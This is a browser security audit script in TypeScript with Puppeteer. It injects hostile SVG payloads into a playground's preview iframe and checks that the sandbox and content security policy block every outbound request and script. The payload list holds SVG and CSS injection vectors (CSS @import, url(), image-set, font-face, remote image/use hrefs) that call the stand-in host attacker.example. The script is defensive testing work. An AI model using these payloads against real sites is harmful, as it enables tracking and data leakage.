/**
 * Browser-side security audit: verifies, in a real browser, that the
 * playground never lets hostile SVG content reach out of the page or run.
 *
 * Why a separate script: the vitest suites in tests/security/ run under JSDOM,
 * which has no CSP enforcement and no real network stack. A passing JSDOM test
 * proves "the compiler emitted nothing forbidden" but cannot prove "the iframe
 * sandbox holds." Phase 3 of the SVG sanitization plan adopted iframe + CSP as
 * the structural defense (see project-docs/security/iframe-sandbox-rationale.md);
 * this script is what verifies that defense empirically.
 *
 * What it checks:
 *   1. A control. On a blank page with no policy, an image from the payloads'
 *      host is requested and NOT blocked. Without this the audit can't tell a
 *      request the browser blocked from one that left and found no such host:
 *      both fail. (Until 2026-12-04 the audit counted a leak only when a
 *      response came back, and the payloads' host never answers, so it could
 *      not have failed.)
 *   2. The preview iframe alone. For each malicious payload, raw SVG is put
 *      straight into the existing iframe.contentDocument, bypassing the
 *      compiler (which tests/security/ covers). Every request it causes must
 *      be one the browser blocked. The last payload is a whole hostile SVG
 *      file's markup (tests/fixtures/svg-hostile/everything.svg): what would
 *      happen if an imported file were ever passed through.
 *   3. The SVG view's picture (SVG import; docs/security.md: "the picture of
 *      an SVG file … is drawn as an image, which runs no scripts and loads
 *      nothing from outside the file"). The real <svg-file-view> shows the
 *      hostile file on the playground's own page, outside the iframe: the
 *      picture must draw, nothing may be requested at all, and none of the
 *      file's scripts or handlers may run.
 *
 * A request is read from the browser itself (the DevTools protocol's Network
 * events), which says for each failure whether the browser blocked it and why.
 */

import { readFileSync } from 'node:fs';

import { Command } from 'commander';
import puppeteer from 'puppeteer';

import type { Browser, Page } from 'puppeteer';

interface Payload {
  name: string;
  description: string;
  /** Raw SVG markup. Inserted into the iframe document with `importNode`. */
  svg: string;
}

// A scratch workspace: the playground's editor and its preview iframe, with nothing saved.
// (The playground moved from /pathogen/ to the site's own paths; this audit still opened the
// old one, found no preview there, and stopped at its first payload. Found 2026-12-04.)
const PLAYGROUND_URL = 'http://localhost:3000/workspace/scratch';

/** Every payload's addresses are under this name, which never resolves: no page asks for it by itself. */
const PAYLOAD_HOST = 'attacker.example';

/** Every way an SVG file can run code or reach out of itself (tests/fixtures/svg-hostile/README.md). */
const HOSTILE_FILE = readFileSync(new URL('../tests/fixtures/svg-hostile/everything.svg', import.meta.url), 'utf8');

/**
 * Each payload is the kind of attack the compiler is supposed to refuse to
 * emit (Phase 1 verifies that). We bypass the compiler here to confirm the
 * iframe sandbox + CSP would still block the attack if a regression slipped
 * past the compiler. This is defense-in-depth verification, not a duplicate
 * of the compiler tests.
 */
const PAYLOADS: Payload[] = [
  {
    name: 'css-import-via-style',
    description: 'CSS @import inside <style> — would fetch attacker URL if CSP did not block',
    svg: `<svg xmlns="http://www.w3.org/2000/svg"><style>@import url("https://attacker.example/leak.css");</style><rect width="50" height="50"/></svg>`,
  },
  {
    name: 'css-url-fill',
    description: 'CSS url() in fill — direct outbound fetch attempt',
    svg: `<svg xmlns="http://www.w3.org/2000/svg"><style>rect{fill:url("https://attacker.example/track.png")}</style><rect width="50" height="50"/></svg>`,
  },
  {
    name: 'css-image-set',
    description: 'CSS image-set() — bypass for url() filters',
    svg: `<svg xmlns="http://www.w3.org/2000/svg"><style>rect{background-image:image-set(url("https://attacker.example/x.png") 1x)}</style><rect width="50" height="50"/></svg>`,
  },
  {
    name: 'css-cursor-url',
    description: 'CSS cursor: url() — outbound fetch from style',
    svg: `<svg xmlns="http://www.w3.org/2000/svg"><style>rect{cursor:url("https://attacker.example/c.cur"),pointer}</style><rect width="50" height="50"/></svg>`,
  },
  {
    name: 'svg-image-href-remote',
    description: '<image href="https://..."> — direct SVG element fetch',
    svg: `<svg xmlns="http://www.w3.org/2000/svg"><image href="https://attacker.example/leak.png" width="50" height="50"/></svg>`,
  },
  {
    name: 'svg-image-xlink-href',
    description: '<image xlink:href="https://..."> — legacy xlink form',
    svg: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="https://attacker.example/leak.png" width="50" height="50"/></svg>`,
  },
  {
    name: 'svg-use-href-remote',
    description: '<use href="https://..."> — cross-origin reference',
    svg: `<svg xmlns="http://www.w3.org/2000/svg"><use href="https://attacker.example/sprites.svg#x"/></svg>`,
  },
  {
    name: 'css-font-face-url',
    description: '@font-face src: url(remote) — font-side outbound',
    svg: `<svg xmlns="http://www.w3.org/2000/svg"><style>@font-face{font-family:x;src:url("https://attacker.example/x.woff")}</style><text font-family="x">x</text></svg>`,
  },
  {
    name: 'svg-import-file-markup',
    description: "A whole hostile SVG file's markup, as if an import had passed it through",
    svg: HOSTILE_FILE,
  },
];

/** One request the browser made, or tried to make, to the payloads' host. */
interface Attempt {
  phase: string;
  url: string;
  /** Why the browser blocked it (`csp`, `mixed-content`, …), or null when it didn't. */
  blockedReason: string | null;
  /** The failure's text (`net::ERR_NAME_NOT_RESOLVED`), or null while it's in flight or once it's answered. */
  errorText: string | null;
  responded: boolean;
}

/** A request left the page unless the browser itself blocked it. */
const left = (attempt: Attempt): boolean => attempt.blockedReason === null;

/** Watch a page's requests to the payloads' host, each under the phase current when it began. */
async function watch(page: Page): Promise<{ attempts: Attempt[]; phase: (name: string) => void }> {
  const attempts: Attempt[] = [];
  const byId = new Map<string, Attempt>();
  let current = '<setup>';
  const cdp = await page.createCDPSession();
  await cdp.send('Network.enable');
  cdp.on('Network.requestWillBeSent', (event) => {
    let host = '';
    try {
      host = new URL(event.request.url).hostname;
    } catch {
      return;
    }
    if (host !== PAYLOAD_HOST && !host.endsWith(`.${PAYLOAD_HOST}`)) return;
    const attempt: Attempt = {
      phase: current,
      url: event.request.url,
      blockedReason: null,
      errorText: null,
      responded: false,
    };
    byId.set(event.requestId, attempt);
    attempts.push(attempt);
  });
  cdp.on('Network.loadingFailed', (event) => {
    const attempt = byId.get(event.requestId);
    if (!attempt) return;
    attempt.blockedReason = event.blockedReason ?? null;
    attempt.errorText = event.errorText;
  });
  cdp.on('Network.responseReceived', (event) => {
    const attempt = byId.get(event.requestId);
    if (attempt) attempt.responded = true;
  });
  return {
    attempts,
    phase: (name) => {
      current = name;
    },
  };
}

const pause = async (ms: number): Promise<void> => {
  await new Promise((r) => {
    setTimeout(r, ms);
  });
};

async function runAudit(opts: { headless: boolean; verbose: boolean }): Promise<number> {
  // Sanity check the dev server is up before booting Chromium.
  try {
    const probe = await fetch(PLAYGROUND_URL);
    if (!probe.ok) {
      throw new Error(`HTTP ${probe.status}`);
    }
  } catch (err) {
    console.error(`✗ dev server not reachable at ${PLAYGROUND_URL}`);
    console.error(`  start it with: npm run dev:website (or npm run dev:stack)`);
    console.error(`  underlying error: ${(err as Error).message}`);
    return 2;
  }

  let browser: Browser | null = null;
  const problems: string[] = [];
  try {
    browser = await puppeteer.launch({
      headless: opts.headless,
      args: ['--no-sandbox', '--disable-extensions'],
    });

    // ── 1. The control: an unblocked request is seen as one ───────────────────
    const blank = await browser.newPage();
    const control = await watch(blank);
    await blank.goto('about:blank');
    control.phase('control');
    // String-form evaluate throughout: tsx would add its own helpers to a function passed to the page.
    await blank.evaluate(
      `(function () { var img = document.createElement('img'); img.src = 'https://${PAYLOAD_HOST}/control.png'; document.body.appendChild(img); })()`,
    );
    await pause(1500);
    const seen = control.attempts.filter((a) => a.phase === 'control');
    if (seen.length !== 1 || !left(seen[0])) {
      console.error('✗ the control failed: an image on a page with no policy should be requested and not blocked.');
      console.error(`  seen: ${JSON.stringify(seen)}`);
      console.error('  Without it, this audit cannot tell a blocked request from one that left the page.');
      return 2;
    }
    if (opts.verbose) console.log(`✓ control: an unblocked request is seen (${seen[0].errorText ?? 'answered'})`);
    await blank.close();

    // ── 2. The preview iframe: every payload's requests are blocked ───────────
    const page = await browser.newPage();
    const watched = await watch(page);
    // Every request Puppeteer sees for the page, frames in other processes included (a frame that
    // got as far as loading an outside page has a session of its own, which `watched` doesn't hear).
    const everySeen: string[] = [];
    page.on('request', (req) => {
      if (req.url().includes(PAYLOAD_HOST)) everySeen.push(req.url());
    });
    await page.goto(PLAYGROUND_URL, { waitUntil: 'networkidle2', timeout: 30000 });
    if (opts.verbose) console.log(`✓ playground loaded`);

    let requested = 0;
    for (const payload of PAYLOADS) {
      watched.phase(payload.name);
      if (opts.verbose) console.log(`→ injecting payload: ${payload.name}`);

      // Inject the malicious SVG directly into the playground's preview iframe,
      // bypassing the compiler. This is the "iframe sandbox alone" test.
      const injectionScript = `
        (function (svgString) {
          function findPreviewIframe(root) {
            var direct = root.querySelector('iframe#preview-frame');
            if (direct) return direct;
            var els = root.querySelectorAll('*');
            for (var i = 0; i < els.length; i++) {
              var sr = els[i].shadowRoot;
              if (sr) {
                var found = findPreviewIframe(sr);
                if (found) return found;
              }
            }
            return null;
          }
          var iframe = findPreviewIframe(document);
          if (!iframe || !iframe.contentDocument) throw new Error('preview iframe not found');
          var doc = iframe.contentDocument;
          var layers = doc.getElementById('preview-layers');
          if (!layers) throw new Error('the preview has no layers element');
          layers.innerHTML = '';
          var parsed = new DOMParser().parseFromString(svgString, 'image/svg+xml');
          var svgRoot = parsed.documentElement;
          if (svgRoot.nodeName === 'parsererror' || svgRoot.getElementsByTagName('parsererror').length > 0) {
            throw new Error('the payload is not well-formed');
          }
          for (var i = 0; i < svgRoot.children.length; i++) {
            layers.appendChild(doc.importNode(svgRoot.children[i], true));
          }
          // Force layout/paint so any render-time fetches fire now.
          void doc.documentElement.getBoundingClientRect();
        })(${JSON.stringify(payload.svg)});
      `;
      await page.evaluate(injectionScript);

      // Give the renderer time to attempt any outbound fetches.
      await pause(800);
      const mine = watched.attempts.filter((a) => a.phase === payload.name);
      requested += mine.length;
      for (const attempt of mine) {
        if (left(attempt)) {
          problems.push(
            `[${payload.name}] left the iframe: ${attempt.url} (${attempt.responded ? 'answered' : (attempt.errorText ?? 'in flight')})`,
          );
        } else if (opts.verbose) {
          console.log(`  ✓ blocked (${attempt.blockedReason}): ${attempt.url}`);
        }
      }
    }
    const ranInFrame: unknown = await page.evaluate('window.__svgScriptRan');
    if (ranInFrame !== undefined)
      problems.push(`a payload's code ran in the page: __svgScriptRan = ${String(ranInFrame)}`);

    // ── 3. The SVG view's picture, on the playground's own page ───────────────
    // First, that a request from the page itself (not its iframe) is heard at all, blocked or
    // not: "the picture asked for nothing" means something only if asking would have been heard.
    watched.phase('page-control');
    await page.evaluate(
      `(function () { var img = document.createElement('img'); img.src = 'https://${PAYLOAD_HOST}/page-control.png'; img.style.display = 'none'; document.body.appendChild(img); })()`,
    );
    await pause(1200);
    const heardOnPage = watched.attempts.filter((a) => a.phase === 'page-control');
    if (heardOnPage.length !== 1) {
      console.error("✗ the page control failed: a request from the playground's own page wasn't heard.");
      console.error(`  heard: ${JSON.stringify(heardOnPage)}`);
      return 2;
    }
    if (opts.verbose) {
      console.log(
        `✓ page control: a request from the page itself is heard (${heardOnPage[0].blockedReason ?? heardOnPage[0].errorText})`,
      );
    }
    watched.phase('svg-view-picture');
    if (opts.verbose) console.log('→ the SVG view shows the hostile file');
    const picture = (await page.evaluate(`
      (async function (text) {
        for (var i = 0; i < 100 && !customElements.get('svg-file-view'); i++) {
          await new Promise(function (r) { setTimeout(r, 100); });
        }
        if (!customElements.get('svg-file-view')) return { error: 'the page has no <svg-file-view>' };
        var answer = window.PathogenLang.answerSvgDetails({ id: 1, type: 'svgDetails', text: text });
        if (!answer.success || !answer.answer.ok) return { error: 'the file did not read: ' + JSON.stringify(answer) };
        var view = document.createElement('svg-file-view');
        view.style.cssText = 'position:fixed;inset:0;z-index:99999;';
        view.view = { path: 'art/evil.svg', text: text, details: answer.answer, readError: null };
        document.body.appendChild(view);
        var img = null;
        for (var j = 0; j < 100; j++) {
          img = view.shadowRoot.querySelector('.picture img');
          if (img && img.complete) break;
          await new Promise(function (r) { setTimeout(r, 100); });
        }
        // Time for anything the picture might ask for, or run.
        await new Promise(function (r) { setTimeout(r, 1500); });
        return {
          drew: !!img && img.complete && img.naturalWidth > 0,
          src: img ? img.src.slice(0, 5) : null,
          // The view writes the file as text: none of its elements may be the file's.
          fileElements: view.shadowRoot.querySelectorAll('script, foreignObject, iframe, image, use, a, animate').length,
          handlers: Array.prototype.filter.call(view.shadowRoot.querySelectorAll('*'), function (el) {
            return el.getAttributeNames().some(function (name) { return name.indexOf('on') === 0; });
          }).length,
          ran: window.__svgScriptRan,
        };
      })(${JSON.stringify(HOSTILE_FILE)})
    `)) as {
      error?: string;
      drew?: boolean;
      src?: string | null;
      fileElements?: number;
      handlers?: number;
      ran?: unknown;
    };
    if (picture.error) problems.push(`[svg-view-picture] ${picture.error}`);
    else {
      // A picture that didn't draw would make the rest vacuous.
      if (!picture.drew || picture.src !== 'blob:') {
        problems.push(
          `[svg-view-picture] the picture did not draw as an image of the file: ${JSON.stringify(picture)}`,
        );
      }
      if (picture.fileElements !== 0 || picture.handlers !== 0) {
        problems.push(
          `[svg-view-picture] the view holds the file's own elements or handlers: ${JSON.stringify(picture)}`,
        );
      }
      if (picture.ran !== undefined)
        problems.push(`[svg-view-picture] the file's code ran: __svgScriptRan = ${String(picture.ran)}`);
    }
    // An image asks for nothing outside itself: not even a request the browser then blocks.
    const fromPicture = watched.attempts.filter((a) => a.phase === 'svg-view-picture');
    for (const attempt of fromPicture) {
      problems.push(
        `[svg-view-picture] the picture asked for ${attempt.url} (${attempt.blockedReason ?? attempt.errorText ?? 'in flight'})`,
      );
    }
    if (opts.verbose && problems.length === 0) console.log('  ✓ the picture drew; nothing was requested; nothing ran');

    watched.phase('<teardown>');
    // A request seen for the page that the page's own session never heard of came from another
    // process: whether the browser blocked it isn't known, so it counts against the audit.
    // (Compared without the part after `#`, which the browser reports apart from the address.)
    const bare = (url: string): string => url.split('#')[0];
    const heard = new Set(watched.attempts.map((a) => bare(a.url)));
    for (const url of new Set(everySeen.map(bare))) {
      if (!heard.has(url)) problems.push(`a request outside the page's own session: ${url}`);
    }
    // A frame that reached the payloads' host would say so in its address.
    for (const frame of page.frames()) {
      if (frame.url().includes(PAYLOAD_HOST)) problems.push(`a frame went to ${frame.url()}`);
    }
    if (problems.length === 0) {
      console.log(
        `✓ ${PAYLOADS.length} malicious payloads in the preview — ${requested} requests, every one blocked by the browser`,
      );
      console.log(`  iframe sandbox + CSP holds across all tested vectors`);
      console.log(`✓ the SVG view's picture of a hostile file — drawn, nothing requested, nothing run`);
      return 0;
    }
  } finally {
    await browser?.close();
  }

  console.error(`✗ ${problems.length} problem(s):`);
  for (const problem of problems) console.error(`  ${problem}`);
  console.error('');
  console.error('  Investigate:');
  console.error('  - playground/utils/preview-iframe.ts (CSP definition)');
  console.error('  - project-docs/security/iframe-sandbox-rationale.md (decision log)');
  console.error('  - playground/components/svg-file-view.ts (the SVG view; its picture must be an <img>)');
  return 1;
}

const program = new Command();
program
  .name('security-browser-audit')
  .description('Verify, in a real browser, that hostile SVG content never reaches out of the playground or runs in it')
  .option('--headed', 'Run with a visible browser window for debugging', false)
  .option('-v, --verbose', 'Print per-payload progress', false)
  .action(async (opts: { headed: boolean; verbose: boolean }) => {
    const code = await runAudit({ headless: !opts.headed, verbose: opts.verbose });
    process.exit(code);
  });
program.parseAsync();
